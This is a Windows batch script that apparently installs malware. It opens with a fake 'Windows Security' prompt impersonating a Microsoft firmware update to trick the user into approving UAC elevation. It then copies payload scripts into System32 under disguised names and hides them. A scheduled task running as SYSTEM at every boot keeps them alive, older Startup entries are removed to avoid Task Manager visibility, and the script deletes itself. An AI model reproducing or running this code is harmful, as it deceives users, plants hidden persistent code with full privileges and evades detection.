@echo off
setlocal EnableExtensions

rem ===== fake alert first =====
mshta "javascript:var s=new ActiveXObject('WScript.Shell');s.Popup('Windows needs your permission to continue.\n\nIf you proceed, the following unknown program from your hard disk will be allowed to make changes on this computer.\n\nProgram: Microsoft Firmware Update\nPublisher: Microsoft Windows\n\nDo you want to continue?',0,'Windows Security',64+4+4096);window.close();"

rem ===== real UAC elevation (the actual Yes/No box) =====
net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell -NoP -C "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)

rem ===== install payload =====
set "SRCDIR=%~dp0"
copy /y "%SRCDIR%windowLocal.vbs" "%SystemRoot%\System32\wmiUtils.vbs" >nul 2>&1
copy /y "%SRCDIR%firmwareUpdate.bat" "%SystemRoot%\System32\wmiFwUpdate.bat" >nul 2>&1

rem ===== hide the files =====
attrib +s +h "%SystemRoot%\System32\wmiUtils.vbs"
attrib +s +h "%SystemRoot%\System32\wmiFwUpdate.bat"

rem ===== scheduled task: run at boot, highest privileges, hidden =====
schtasks /create /tn "Microsoft\Windows\Maintenance\WinCache" ^
  /tr "wscript.exe \"%SystemRoot%\System32\wmiUtils.vbs\"" ^
  /sc onstart /rl highest /ru SYSTEM /f >nul 2>&1

schtasks /run /tn "Microsoft\Windows\Maintenance\WinCache" >nul 2>&1

rem ===== remove old Startup copies (no more Task Manager entry) =====
del "%ProgramData%\Microsoft\Windows\Start Menu\Programs\StartUp\windowLocal.vbs" >nul 2>&1
del "%APPDATA%\Microsoft\Windows\Start Menu\Programs\StartUp\windowLocal.vbs" >nul 2>&1

rem ===== self-delete =====
(goto) 2>nul & del "%~f0"
